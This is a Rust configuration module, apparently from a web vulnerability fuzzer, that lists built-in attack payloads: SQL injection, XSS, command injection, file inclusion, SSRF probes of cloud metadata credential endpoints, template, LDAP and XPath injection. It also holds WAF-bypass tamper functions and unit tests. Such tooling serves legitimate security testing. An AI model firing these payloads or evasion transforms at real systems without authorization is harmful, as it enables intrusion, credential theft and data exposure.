// config.rs — payload sets (built-in + JSON file) and technique selection.

use anyhow::{Context, Result};
use serde_json::Value;
use std::collections::BTreeMap;

pub const TECHNIQUES: &[&str] = &["sqli", "xss", "cmdi", "lfi", "ssrf", "ssti", "redirect", "crlf", "ldap", "xpath"];

/// Host used as the open-redirect canary.
pub const REDIRECT_CANARY: &str = "fuzzhive.example";

/// Sleep payloads per DBMS: (label, payload, expected sleep in ms).
pub const TIME_SQLI: &[(&str, &str, u64)] = &[
    ("mysql", "' AND SLEEP(3)-- -", 3000),
    ("postgres", "' AND pg_sleep(3)-- -", 3000),
    ("mssql", "'; WAITFOR DELAY '0:0:3'-- -", 3000),
    ("generic", "' AND (SELECT 1 FROM (SELECT SLEEP(3))a)-- -", 3000),
];

/// UNION-based payloads sweeping the column count; the marker is placed in
/// the first column so a successful union echoes it into the page.
pub fn union_payloads(marker: &str, max_cols: usize) -> Vec<(usize, String)> {
    (1..=max_cols)
        .map(|n| {
            let mut cols = vec![format!("'{}'", marker)];
            cols.extend(std::iter::repeat("NULL".to_string()).take(n - 1));
            (n, format!("' UNION SELECT {}-- -", cols.join(",")))
        })
        .collect()
}

pub fn builtin_payloads() -> BTreeMap<String, Vec<String>> {
    let mut m: BTreeMap<String, Vec<String>> = BTreeMap::new();
    m.insert("sqli".into(), vec![
        "'".into(),
        "\"".into(),
        "') OR ('1'='1".into(),
        "1' ORDER BY 1-- -".into(),
        "admin'-- -".into(),
        "' OR 'x'='x".into(),
        "1) OR 1=1-- -".into(),
        "' AND SLEEP(3)-- -".into(),
    ]);
    m.insert("xss".into(), vec![
        "<script>alert(1)</script>".into(),
        "\"><svg/onload=alert(1)>".into(),
        "'><img src=x onerror=alert(1)>".into(),
        "javascript:alert(1)".into(),
        "';alert(1);//".into(),
        "</script><script>alert(1)</script>".into(),
    ]);
    m.insert("cmdi".into(), vec![
        "; echo {MARKER}".into(),
        "| echo {MARKER}".into(),
        "&& echo {MARKER}".into(),
        "& echo {MARKER}".into(),
        "$(echo {MARKER})".into(),
        "`echo {MARKER}`".into(),
    ]);
    m.insert("lfi".into(), vec![
        "../../../../etc/passwd".into(),
        "/etc/passwd".into(),
        "....//....//....//etc/passwd".into(),
        "..\\..\\..\\..\\windows\\win.ini".into(),
        "C:\\Windows\\win.ini".into(),
        "..%2f..%2f..%2f..%2fetc%2fpasswd".into(),
        "php://filter/convert.base64-encode/resource=C:\\Windows\\win.ini".into(),
        "php://filter/convert.base64-encode/resource=/etc/passwd".into(),
        "/proc/self/environ".into(),
    ]);
    m.insert("ssrf".into(), vec![
        "{CALLBACK}".into(),
        "http://169.254.169.254/latest/meta-data/".into(),
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/".into(),
        "http://127.0.0.1:18111/metadata".into(),
        "file:///C:/Windows/win.ini".into(),
        "file:///etc/passwd".into(),
    ]);
    m.insert("ssti".into(), vec![
        "{{7331*7}}".into(),
        "${7331*7}".into(),
        "<%= 7331*7 %>".into(),
        "#{7331*7}".into(),
    ]);
    m.insert("redirect".into(), vec![
        format!("https://{}/", REDIRECT_CANARY),
        format!("//{}/", REDIRECT_CANARY),
        format!("http://{}/", REDIRECT_CANARY),
        format!("/\\\\{}/", REDIRECT_CANARY),
    ]);
    m.insert("crlf".into(), vec![
        "\r\nX-FuzzHive-Injected: {MARKER}".into(),
        "\r\nSet-Cookie: fuzzhive={MARKER}".into(),
    ]);
    m.insert("dir".into(), vec![
        "admin".into(), "login".into(), "backup".into(), "uploads".into(),
        "robots.txt".into(), ".git/HEAD".into(), "server-status".into(), "debug".into(),
    ]);
    m.insert("ldap".into(), vec![
        "*)(uid=*".into(),
        "admin)(&)".into(),
        "*))(|(password=*".into(),
        ")(|(cn=*".into(),
        "*)(objectClass=*".into(),
    ]);
    m.insert("xpath".into(), vec![
        "' or '1'='1".into(),
        "x' or 1=1 or 'x'='x".into(),
        "'] | //* | //*['".into(),
        "1' and count(/*)=1 or '1'='1".into(),
        "']/../..".into(),
    ]);
    m
}

/// Merge built-in payloads with a user JSON file (keys are lowercased;
/// arrays extend, strings are appended).
pub fn load_payloads(file: Option<&std::path::Path>) -> Result<BTreeMap<String, Vec<String>>> {
    let mut map = builtin_payloads();
    if let Some(p) = file {
        let text = std::fs::read_to_string(p)
            .with_context(|| format!("cannot read {}", p.display()))?;
        let v: Value = serde_json::from_str(&text)
            .with_context(|| format!("invalid JSON in {}", p.display()))?;
        let obj = v.as_object().context("payload file must be a JSON object")?;
        for (k, val) in obj {
            let key = k.to_lowercase();
            let list: Vec<String> = match val {
                Value::Array(a) => a.iter().filter_map(|x| x.as_str().map(|s| s.to_string())).collect(),
                Value::String(s) => vec![s.clone()],
                _ => continue,
            };
            map.entry(key).or_default().extend(list);
        }
    }
    Ok(map)
}

pub fn pct_encode(s: &str) -> String {
    let mut out = String::new();
    for b in s.bytes() {
        if b.is_ascii_alphanumeric() || b"-._~".contains(&b) {
            out.push(b as char);
        } else {
            out.push_str(&format!("%{:02X}", b));
        }
    }
    out
}

/// Base64 (standard alphabet, padded) for the `encode64` tamper.
fn b64_encode(data: &[u8]) -> String {
    const A: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for chunk in data.chunks(3) {
        let n = ((chunk[0] as u32) << 16)
            | ((*chunk.get(1).unwrap_or(&0) as u32) << 8)
            | (*chunk.get(2).unwrap_or(&0) as u32);
        out.push(A[((n >> 18) & 63) as usize] as char);
        out.push(A[((n >> 12) & 63) as usize] as char);
        out.push(if chunk.len() > 1 { A[((n >> 6) & 63) as usize] as char } else { '=' });
        out.push(if chunk.len() > 2 { A[(n & 63) as usize] as char } else { '=' });
    }
    out
}

/// WAF-bypass payload transformations (catana-style tamper set).
pub fn apply_tamper(name: &str, payload: &str) -> String {
    match name.to_lowercase().as_str() {
        "" | "none" => payload.to_string(),
        "randomcase" => payload
            .chars()
            .enumerate()
            .map(|(i, c)| if i % 2 == 0 { c.to_uppercase().to_string() } else { c.to_lowercase().to_string() })
            .collect(),
        "urlencode" => pct_encode(payload),
        "double_urlencode" => pct_encode(&pct_encode(payload)),
        "sqlcomment" => format!("/*!50000{}*/", payload),
        "xsshex" => payload.chars().map(|c| format!("&#x{:x};", c as u32)).collect(),
        "space2comment" => payload.replace(' ', "/**/"),
        "encode64" => b64_encode(payload.as_bytes()),
        "apostrophe2nullencode" => payload.replace('\'', "%00%27"),
        "rand_comment" => {
            // Insert /**/ at pseudo-random positions (deterministic per
            // payload, so the same input yields the same output).
            let mut out = String::new();
            let mut h: u64 = 0x9E37_79B9_7F4A_7C15;
            let mut inserted = false;
            for c in payload.chars() {
                h ^= c as u64;
                h = h.wrapping_mul(0x1000_0000_1b3) ^ (h >> 29);
                if (h >> 40) & 3 == 0 {
                    out.push_str("/**/");
                    inserted = true;
                }
                out.push(c);
            }
            if !inserted && payload.chars().count() > 1 {
                let mut it = payload.chars();
                let first = it.next().unwrap_or_default();
                out = format!("{}/**/{}", first, it.collect::<String>());
            }
            out
        }
        _ => payload.to_string(),
    }
}

pub fn selected_techs(s: &str) -> Vec<String> {
    s.split(',')
        .map(|x| x.trim().to_lowercase())
        .filter(|x| !x.is_empty())
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn builtin_has_all_techniques() {
        let m = builtin_payloads();
        for t in TECHNIQUES {
            assert!(m.contains_key(*t), "missing {}", t);
            assert!(!m[*t].is_empty());
        }
        assert!(m.contains_key("dir"));
    }

    #[test]
    fn tech_list_parsing() {
        assert_eq!(selected_techs("sqli, XSS ,,lfi"), vec!["sqli", "xss", "lfi"]);
        assert!(selected_techs("").is_empty());
    }

    #[test]
    fn union_sweep() {
        let p = union_payloads("MARK", 3);
        assert_eq!(p.len(), 3);
        assert_eq!(p[0].1, "' UNION SELECT 'MARK'-- -");
        assert_eq!(p[2].1, "' UNION SELECT 'MARK',NULL,NULL-- -");
    }

    #[test]
    fn tampers() {
        assert_eq!(apply_tamper("none", "' OR 1=1"), "' OR 1=1");
        assert_eq!(apply_tamper("randomcase", "abcd"), "AbCd");
        assert_eq!(apply_tamper("urlencode", "a b'"), "a%20b%27");
        assert_eq!(apply_tamper("sqlcomment", "1"), "/*!500001*/");
        assert_eq!(apply_tamper("space2comment", "1 OR 2"), "1/**/OR/**/2");
        assert_eq!(apply_tamper("xsshex", "<x>"), "&#x3c;&#x78;&#x3e;");
        assert_eq!(apply_tamper("unknown", "p"), "p");
    }

    #[test]
    fn original_tampers_ported() {
        assert_eq!(apply_tamper("encode64", "abc"), "YWJj");
        assert_eq!(apply_tamper("double_urlencode", "a b"), "a%2520b");
        assert_eq!(apply_tamper("apostrophe2nullencode", "' OR 1=1"), "%00%27 OR 1=1");
        let t = apply_tamper("rand_comment", "1 OR 1=1");
        assert!(t.contains("/**/"));
        assert_eq!(t.replace("/**/", ""), "1 OR 1=1");
    }
}
